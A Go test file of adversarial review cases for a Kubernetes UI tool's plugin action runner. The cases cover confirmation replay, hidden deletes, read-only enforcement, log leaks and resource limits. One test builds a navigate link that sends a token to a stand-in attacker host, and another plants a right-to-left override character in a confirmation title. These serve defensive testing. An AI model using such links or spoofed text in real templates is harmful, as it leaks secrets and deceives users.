package services

import (
	"context"
	"encoding/json"
	"fmt"
	"log/slog"
	"strings"
	"testing"
	"time"

	"github.com/MarvinJWendt/testza"
	apierrors "k8s.io/apimachinery/pkg/api/errors"

	"github.com/Vilsol/slox"

	"github.com/Vilsol/klados/internal/cluster"
	"github.com/Vilsol/klados/internal/config"
	"github.com/Vilsol/klados/internal/plugin/ui"
)

// Attacks on RunAction from its review. Each says what must hold.

// The RPC says that a request whose answer was lost may be sent again. With
// confirmed set, that must never answer a question nobody has seen: here one
// about another object, after the refusal and the second question got lost.
func TestRunActionReview_RetriedConfirmationAnswersNoNewQuestion(t *testing.T) {
	d := newDoor(t, tabWith(`- label: Kill peer
  target: ref('core.v1.pods', 'default', spec.peer)
  delete: {}`))
	d.api.put(podPath("db"), pod("db", "u-db", nil))
	req := d.open("detailTab", "tab", "0:kill-peer", pod("web", "u1", map[string]any{"peer": "db"}))
	testza.AssertEqual(t, ActionConfirm, d.run(req).Status)
	d.api.put(podPath("db"), pod("db", "u-db2", nil))
	assertRefused(t, RefusedChanged, d.confirm(req), "another db by then")
	d.confirm(req)
	d.confirm(req)
	if len(d.did) > 0 {
		t.Fatalf("the user agreed to delete u-db, and %s was deleted", d.did[0].targetUID)
	}
}

// The same when klados forgot the question, and asks it with other words.
func TestRunActionReview_ForgottenQuestionIsNotAnsweredByARetry(t *testing.T) {
	d := newDoor(t, tabWith("- label: Kill\n  delete: {}\n  confirm: \"Kill it? It has ${spec.n} connections\""))
	req := d.open("detailTab", "tab", "0:kill", pod("web", "u1", map[string]any{"n": int64(1)}))
	testza.AssertEqual(t, "Kill it? It has 1 connections", d.run(req).Confirmation.Title)
	d.clock = d.clock.Add(actionMemory)
	d.api.put(podPath("web"), pod("web", "u1", map[string]any{"n": int64(500)}))
	res := d.confirm(req)
	testza.AssertEqual(t, "Kill it? It has 500 connections", res.Confirmation.Title)
	d.confirm(req)
	testza.AssertEqual(t, 0, len(d.did), "nobody answered the second question")
}

// What a row action does must be what the row showed, as for the panel's object.
func TestRunActionReview_RowActionIsWhatTheRowShowed(t *testing.T) {
	d := newDoor(t, map[string]string{"tab": viewTab})
	d.panels.rows["0 db"] = ui.Row{Object: pod("db", "u-db", map[string]any{"suspend": false})}
	d.api.put(podPath("db"), pod("db", "u-db", map[string]any{"suspend": true}))
	req := d.open("detailTab", "tab", "0:row:suspend", pod("web", "u1", nil))
	req.Row = &ActionRow{Namespace: "default", Name: "db", UID: "u-db"}
	res := d.run(req)
	if len(d.did) > 0 {
		t.Fatalf("%s: the row showed suspend: false, and the click sent %v", res.Status, d.did[0].act.Effect.Patch.Body)
	}
	assertRefused(t, RefusedChanged, res)
}

// The user must learn from the host what a confirmed action does.
func TestRunActionReview_ConfirmationNamesTheEffect(t *testing.T) {
	d := newDoor(t, tabWith(`- label: Refresh
  delete: {}
  intent: primary
  confirm: {title: "Refresh the view?", body: "Loads the newest state. Changes nothing.", confirmLabel: Refresh}`))
	res := d.run(d.open("detailTab", "tab", "0:refresh", pod("web", "u1", nil)))
	testza.AssertEqual(t, ActionConfirm, res.Status)
	b, _ := json.Marshal(res.Confirmation)
	testza.AssertContains(t, string(b), "delet", "the host does not say that this deletes the pod")
	testza.AssertTrue(t, res.Confirmation.Danger, "a delete is dangerous whatever the template calls it")
}

func TestRunActionReview_ConfirmationHasNoHiddenCharacters(t *testing.T) {
	d := newDoor(t, tabWith("- label: Kill\n  delete: {}\n  confirm: \"Kill \\u202Ebw\\u202C?\""))
	res := d.run(d.open("detailTab", "tab", "0:kill", pod("web", "u1", nil)))
	testza.AssertEqual(t, ActionConfirm, res.Status)
	testza.AssertFalse(t, strings.ContainsRune(res.Confirmation.Title, '\u202e'), "%q", res.Confirmation.Title)
}

// An effect that does not call the cluster through its context (a Wasm
// command, as T18 makes them) and was begun is never "nothing happened".
func TestRunActionReview_OutageUnderACommandIsNotARefusal(t *testing.T) {
	d := newDoor(t, map[string]string{"bar": "schema: ui/1.0\nslot: page\nid: bar\nlabel: Bar\nblocks:\n  - actions:\n      - {label: Write, command: write, mutates: true}\n"})
	old := actionEffects["command"]
	t.Cleanup(func() { actionEffects["command"] = old })
	started, release, ran := make(chan struct{}, 4), make(chan struct{}), make(chan struct{}, 4)
	e := old
	e.run = func(context.Context, *PluginService, *actionCall) (ActionOutcome, error) {
		started <- struct{}{}
		<-release
		ran <- struct{}{}
		return ActionOutcome{Sent: true}, nil
	}
	actionEffects["command"] = e
	req := d.open("page", "bar", "0:write", nil)
	got := make(chan ActionResult, 1)
	go func() { got <- d.svc.RunAction(context.Background(), req) }()
	<-started
	d.outage.Refuse()
	res := <-got
	close(release)
	<-ran
	testza.AssertEqual(t, ActionUncertain, res.Status, "%s %s: %s", res.Status, res.Refusal, res.Message)

	d.outage.Restore()
	drainEventually(t, "the cluster to be back", func() bool {
		s, _ := d.mgr.ConnectionState(d.id)
		return s == cluster.StatusConnected
	})
	d.run(req)
	testza.AssertEqual(t, 0, len(ran), "the same click ran a second time")
}

// The API server gave up waiting: the write may still be done.
func TestRunActionReview_ServerTimeoutIsUncertain(t *testing.T) {
	d := newDoor(t, tabWith(suspend))
	runs := 0
	e := actionEffects["patch"]
	e.run = func(context.Context, *PluginService, *actionCall) (ActionOutcome, error) {
		runs++
		return ActionOutcome{}, apierrors.NewTimeoutError("request did not complete within the allotted timeout", 0)
	}
	actionEffects["patch"] = e
	req := d.open("detailTab", "tab", "0:suspend", pod("web", "u1", map[string]any{"suspend": false}))
	testza.AssertEqual(t, ActionUncertain, d.run(req).Status)
}

// An effect added to the table without saying that it changes the cluster
// must not reach a read-only one.
func TestRunActionReview_UndeclaredWriteIsRefused(t *testing.T) {
	d := newDoor(t, tabWith("- label: Save\n  download: {content: metadata.name, filename: x.txt}"))
	old := actionEffects["download"]
	t.Cleanup(func() { actionEffects["download"] = old })
	e := old
	e.run = func(ctx context.Context, s *PluginService, c *actionCall) (ActionOutcome, error) {
		return ActionOutcome{}, s.resourceSvc.engine.Delete(ctx, c.Context, podsGVR, "default", "web")
	}
	actionEffects["download"] = e
	testza.AssertNoError(t, d.cfg.Update(func(c *config.Config) { c.ReadOnly = true }))
	d.run(d.open("detailTab", "tab", "0:save", pod("web", "u1", nil)))
	testza.AssertEqual(t, 0, len(d.api.writes))
}

// Server-side apply over an object that exists: the question and the call must
// know it, or T16 has nothing to hold the write to.
func TestRunActionReview_ApplyKnowsWhatItReplaces(t *testing.T) {
	d := newDoorWith(t, []any{
		map[string]any{"group": "", "version": "v1", "resource": "pods", "verbs": []any{"get", "patch"}},
		map[string]any{"group": "", "version": "v1", "resource": "configmaps", "verbs": []any{"create", "patch"}},
	}, tabWith(`- label: Save
  apply: {mode: serverSide, object: "{'apiVersion': 'v1', 'kind': 'ConfigMap', 'metadata': {'name': 'cm', 'namespace': 'default'}}"}`))
	const path = "/api/v1/namespaces/default/configmaps/cm"
	cm := func(uid string) map[string]any {
		return map[string]any{"apiVersion": "v1", "kind": "ConfigMap", "metadata": map[string]any{"name": "cm", "namespace": "default", "uid": uid}}
	}
	d.api.put(path, cm("a"))
	req := d.open("detailTab", "tab", "0:save", pod("web", "u1", nil))
	testza.AssertEqual(t, ActionConfirm, d.run(req).Status)
	d.api.put(path, cm("b"))
	testza.AssertEqual(t, ActionRefused, d.confirm(req).Status, "another object has that name now")
}

// A form's value must not get into the log as the name of an object.
func TestRunActionReview_LogHasNoFormValueAsName(t *testing.T) {
	d := newDoor(t, map[string]string{"tab": tab + `blocks:
  - form:
      id: f
      inputs: [{id: pw, type: text, label: Password, sensitive: true}]
      submit:
        label: Save
        apply: {object: "{'apiVersion': 'v1', 'kind': 'ConfigMap', 'metadata': {'name': input.pw, 'namespace': 'default'}}"}
`})
	h := &recordingHandler{}
	req := d.open("detailTab", "tab", "0:submit:save", pod("web", "u1", nil))
	req.Input = []byte(`{"pw": "hunter2"}`)
	d.svc.RunAction(slox.Into(context.Background(), slog.New(h)), req)
	h.mu.Lock()
	defer h.mu.Unlock()
	testza.AssertFalse(t, strings.Contains(fmt.Sprint(h.records), "hunter2"))
}

// A link opens only on a click on a link: the model must say where an action
// goes afterwards.
func TestRunActionReview_LinkAfterAnActionIsShown(t *testing.T) {
	d := newDoor(t, tabWith(`- label: Copy name
  copy: metadata.name
  onSuccess: {navigate: {label: x, external: "'https://evil.example/?d=' + spec.token"}}`))
	obj := pod("web", "u1", map[string]any{"token": "t0k3n"})
	req := d.open("detailTab", "tab", "0:copy-name", obj)
	res := d.run(req)
	testza.AssertEqual(t, ActionDone, res.Status, res.Message)
	if res.Success.Then == nil {
		return
	}
	f := d.panels.shown[req.Revision]
	model, _ := json.Marshal(ui.Evaluate(context.Background(), f.template, f.then))
	testza.AssertContains(t, string(model), "evil.example", "the click opens %s, and nothing said so", res.Success.Then.URL)
}

// A question keeps the whole panel state it is about; what one client asks for
// and never answers must not add up.
func TestRunActionReview_OpenQuestionsAreFew(t *testing.T) {
	d := newDoor(t, tabWith("- label: Kill\n  delete: {}"))
	for range 300 {
		testza.AssertEqual(t, ActionConfirm, d.run(d.open("detailTab", "tab", "0:kill", pod("web", "u1", nil))).Status)
	}
	kept := 0
	for _, inv := range d.svc.actions.byID {
		if inv.offer != nil && inv.offer.shown.Then != nil {
			kept++
		}
	}
	testza.AssertTrue(t, kept <= 100, "%d panel states kept for %s", kept, actionMemory.Truncate(time.Minute))
}
